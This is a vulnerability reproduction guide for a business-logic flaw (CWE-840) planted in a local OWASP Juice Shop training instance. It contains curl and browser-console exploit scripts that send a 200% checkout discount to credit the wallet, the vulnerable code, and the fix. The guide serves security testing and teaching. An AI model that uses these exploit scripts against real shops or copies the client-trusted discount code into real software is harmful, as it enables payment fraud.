# CWE-840 — Reproduction Steps (OWASP Juice Shop)

**Vulnerability:** Business Logic Error — Checkout trusts a client-supplied discount (CWE-840)
**Related CWEs:** CWE-602 (Client-Side Enforcement), CWE-20 (Improper Input Validation), CWE-682 (Incorrect Calculation)
**Location:** `routes/order.ts` → function `calculateApplicableDiscount` (~line 190)

**In one line:** the checkout endpoint accepts a `discount` value straight from the request body
with no server-side validation. A discount above 100% makes the order total **negative**, so the
wallet is **credited instead of charged** → free money.

```
Attacker sends {"discount": 200} at checkout
   → total = basketTotal − (basketTotal × 200/100)  = NEGATIVE
   → WalletModel.decrement(negativeTotal)           = wallet CREDITED
   → attacker gets free money
```

---

# SETUP — do this once (required for both methods)

The vulnerable code must be present **and** the server rebuilt **and restarted**.
`npm run build` alone is not enough — the running server keeps the old code in memory.

```bash
cd "/Users/apple/Documents/deepika/Juiceshop/juice-shop_discount(CWE_840)"

# 1. Confirm the vulnerable line is present
grep -n "req.body.discount" routes/order.ts
#    Expected: a match near line 192 →  if (req.body.discount !== undefined) { ... }
#    If NOTHING matches, the secure version is active. Re-add the vulnerable block
#    (see "Vulnerable code" at the bottom of this file), then continue.

# 2. Build
npm run build

# 3. Free port 3002 if something is already on it, then start the server
lsof -ti:3002 | xargs kill 2>/dev/null
PORT=3002 npm start
```

Wait for this line, then leave the terminal running:
```
Server listening on port 3002
```

Now pick **ONE** of the two methods below.

---

# METHOD 1 — TERMINAL (curl)

Fastest proof. Run every command in a **new** terminal (leave the server running in the first one).
Copy the whole block below and paste it at once — it runs all steps and prints the result.

```bash
B=http://localhost:3002
EMAIL="attacker_$(date +%s)@test.com"

# 1. Register a new user
curl -s -X POST $B/api/Users -H "Content-Type: application/json" \
  -d "{\"email\":\"$EMAIL\",\"password\":\"Test1234\",\"passwordRepeat\":\"Test1234\",\"securityQuestion\":{\"id\":1},\"securityAnswer\":\"x\"}" >/dev/null

# 2. Log in → grab token + basket id (bid)
LOGIN=$(curl -s -X POST $B/rest/user/login -H "Content-Type: application/json" \
  -d "{\"email\":\"$EMAIL\",\"password\":\"Test1234\"}")
TOKEN=$(echo $LOGIN | python3 -c "import sys,json;print(json.load(sys.stdin)['authentication']['token'])")
BID=$(echo   $LOGIN | python3 -c "import sys,json;print(json.load(sys.stdin)['authentication']['bid'])")

# 3. Add a product to the basket
curl -s -X POST $B/api/BasketItems -H "Content-Type: application/json" -H "Authorization: Bearer $TOKEN" \
  -d "{\"ProductId\":1,\"BasketId\":$BID,\"quantity\":1}" >/dev/null

# 4. Wallet balance BEFORE the attack
BEFORE=$(curl -s $B/rest/wallet/balance -H "Authorization: Bearer $TOKEN" \
  | python3 -c "import sys,json;print(json.load(sys.stdin)['data'])")
echo "Wallet BEFORE = $BEFORE"

# 5. EXPLOIT — check out with a 200% discount
curl -s -X POST $B/rest/basket/$BID/checkout -H "Content-Type: application/json" -H "Authorization: Bearer $TOKEN" \
  -d "{\"orderDetails\":{\"paymentId\":\"wallet\",\"addressId\":1},\"discount\":200}"; echo

# 6. Wallet balance AFTER the attack
AFTER=$(curl -s $B/rest/wallet/balance -H "Authorization: Bearer $TOKEN" \
  | python3 -c "import sys,json;print(json.load(sys.stdin)['data'])")
echo "Wallet AFTER  = $AFTER"

# 7. Verdict
python3 -c "b=$BEFORE;a=$AFTER;print('>>> CWE-840 CONFIRMED: wallet CREDITED (free money)' if a>b else '>>> NOT vulnerable')"
```

**Expected output:**
```
Wallet BEFORE = 0
{"orderConfirmation":"...."}
Wallet AFTER  = 1.99
>>> CWE-840 CONFIRMED: wallet CREDITED (free money)
```

Balance went **up** without paying → vulnerability confirmed.

> **Note:** the correct balance endpoint is `GET /rest/wallet/balance` (uses your token),
> not `/api/Wallets/<id>`.

---

# METHOD 2 — UI (browser)

The checkout screen has **no discount field**, so you shop normally and inject
`discount: 200` into the checkout request from the browser console.

### Step 1 — Open the app
Open **http://localhost:3002** and hard-refresh: **Cmd/Ctrl + Shift + R**.

### Step 2 — Register a new user (in the UI)
Top-right **Account → Login → "Not yet a customer?"** → sign up, e.g.:
- Email: `uitest@test.com`
- Password: `Test1234`
- pick any security question/answer

Then **log in** with that user.

### Step 3 — Add a product to the basket (in the UI)
On the storefront click **"Add to Basket"** on any product.

### Step 4 — Note your starting balance
Open **☰ (menu) → Digital Wallet** (`http://localhost:3002/#/wallet`).
Balance should be **0**.

### Step 5 — Fire the exploit from the console
Press **F12 → Console**, paste the whole script below, and **edit the email/password**
to match the user you registered. (This script logs in again to fetch the real basket id,
makes sure an item is in the basket, then runs the 200% discount — so it works even if the
page hasn't stored the basket id yet.)

```js
(async () => {
  const origin = location.origin;
  const email = `uitest_${Date.now()}@test.com`;   // fresh user, no reseed problem
  const password = 'Test1234';

  await fetch(`${origin}/api/Users`, { method:'POST', headers:{'Content-Type':'application/json'},
    body: JSON.stringify({ email, password, passwordRepeat:password, securityQuestion:{id:1}, securityAnswer:'x' }) });

  const lr = await fetch(`${origin}/rest/user/login`, { method:'POST', headers:{'Content-Type':'application/json'},
    body: JSON.stringify({ email, password }) });
  if (!lr.ok) { console.error('Login failed:', lr.status, await lr.text()); return; }   // safe: reads text
  const login = await lr.json();
  const token = login.authentication.token, bid = login.authentication.bid;
  const H = { 'Content-Type':'application/json', 'Authorization':'Bearer '+token };
  localStorage.setItem('token', token); sessionStorage.setItem('bid', String(bid));
  console.log('new user:', email, '| basket id:', bid);

  await fetch(`${origin}/api/BasketItems`, { method:'POST', headers:H,
    body: JSON.stringify({ ProductId:1, BasketId:bid, quantity:1 }) });

  const bal = () => fetch(`${origin}/rest/wallet/balance`,{headers:H}).then(r=>r.json()).then(d=>d.data);
  const before = await bal(); console.log('wallet BEFORE =', before);

  const res = await fetch(`${origin}/rest/basket/${bid}/checkout`, { method:'POST', headers:H,
    body: JSON.stringify({ orderDetails:{ paymentId:'wallet', addressId:1 }, discount:200 }) }).then(r=>r.json());
  console.log('checkout result =', res);

  const after = await bal(); console.log('wallet AFTER =', after, ' delta =', (after-before).toFixed(2));
  console.log(after>before ? '✅ CWE-840 CONFIRMED: wallet CREDITED (free money)' : '❌ no change');
})();
```

**Expected console output:**
```
logged in, basket id = ...
wallet BEFORE = 0
checkout result = {orderConfirmation: "...."}
wallet AFTER = 1.99
✅ CWE-840 CONFIRMED: wallet CREDITED (free money)
```

### Step 6 — Check the result in the UI
Refresh **☰ → Digital Wallet** (`http://localhost:3002/#/wallet`).
The balance **went UP** (e.g. 0 → 1.99 / 10.35) even though you *bought* something and never
added funds → **CWE-840 confirmed via the UI.** Order History shows a negative-total order.

> **If the balance stays 0:** check the server terminal. `Error: Basket with id=null does not exist.`
> means the console ran with no basket id. The script above prevents this by fetching the real
> basket id at login — make sure you edited the email/password and pasted the whole block.

---

# What to look for (both methods)

| State | Wallet before | Wallet after | Meaning |
|---|---|---|---|
| **Vulnerable** | 0 | **increased** (e.g. 1.99 / 10.35) | 200% discount → negative total → wallet credited ✅ |
| **Fixed** | 0 | unchanged / "Insufficient wallet balance" | discount ignored, charged normally |

---

# Impact

- **Free money** — discount >100% makes the total negative, crediting the wallet.
- **Repeatable fraud** — place orders and gain wallet credit with no payment.
- **Inventory drain** — products are still decremented on fraudulent orders.
- **Corrupted records** — negative-total orders are saved to the database.
- **Downstream abuse** — stolen credit buys deluxe membership and other items.

---

# Verify the fix

Restore the secure code, rebuild, restart, and re-run either method. The wallet is then
**charged** (balance goes down, or "Insufficient wallet balance" at 0) — the discount is ignored.

```bash
cd "/Users/apple/Documents/deepika/Juiceshop/juice-shop_discount(CWE_840)"
cp routes/order.ts.secure-backup routes/order.ts   # restore secure code
npm run build
lsof -ti:3002 | xargs kill 2>/dev/null
PORT=3002 npm start
```

---

# The code

**File:** `routes/order.ts` → function `calculateApplicableDiscount` (~line 190)

**Vulnerable (CWE-840):**
```ts
function calculateApplicableDiscount (basket: BasketModel, req: Request) {
  // Honour a promo discount supplied directly at checkout
  if (req.body.discount !== undefined) {        // ← VULNERABILITY
    return parseInt(req.body.discount)          // ← trusts client, unbounded
  }
  const discount = security.discountFromCoupon(basket.coupon ?? undefined)
  ...
}
```

**Fixed (secure):**
```ts
function calculateApplicableDiscount (basket: BasketModel, req: Request) {
  const discount = security.discountFromCoupon(basket.coupon ?? undefined)
  ...
}
```

**The fix:** never read the discount from the request — only compute it from a server-validated coupon.
